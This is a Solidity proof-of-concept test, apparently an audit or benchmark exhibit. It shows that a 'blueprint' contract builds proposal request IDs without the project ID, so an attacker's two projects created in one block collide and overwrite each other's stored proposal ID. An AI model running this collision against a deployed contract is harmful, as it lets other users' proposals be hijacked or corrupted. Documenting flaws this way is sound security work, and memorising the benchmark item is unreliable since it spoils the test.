// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xA11CE);
        bytes32 projectA = keccak256("project-A");
        bytes32 projectB = keccak256("project-B");
        string memory recParam = "eyJ0eXBlIjoiREEifQ==";
        string memory serverURL = "https://example.invalid";

        vm.startPrank(attacker);
        bytes32 requestA = blueprint.createProjectIDAndProposalRequest(projectA, recParam, serverURL);
        bytes32 requestB = blueprint.createProjectIDAndProposalRequest(projectB, recParam, serverURL);
        vm.stopPrank();

        // Vulnerability: requestID omits projectId, so two distinct projects in the
        // same block collide on the same proposal request ID.
        assertEq(requestA, requestB, "request IDs should collide when projectId is omitted");

        (, bytes32 storedA,) = blueprint.getProjectInfo(projectA);
        (, bytes32 storedB,) = blueprint.getProjectInfo(projectB);
        assertEq(storedA, requestA, "project A proposal ID mismatch");
        assertEq(storedB, requestA, "project B proposal ID mismatch");
        assertEq(blueprint.getLatestProposalRequestID(attacker), requestA, "latest proposal overwritten/colliding");
    }
}
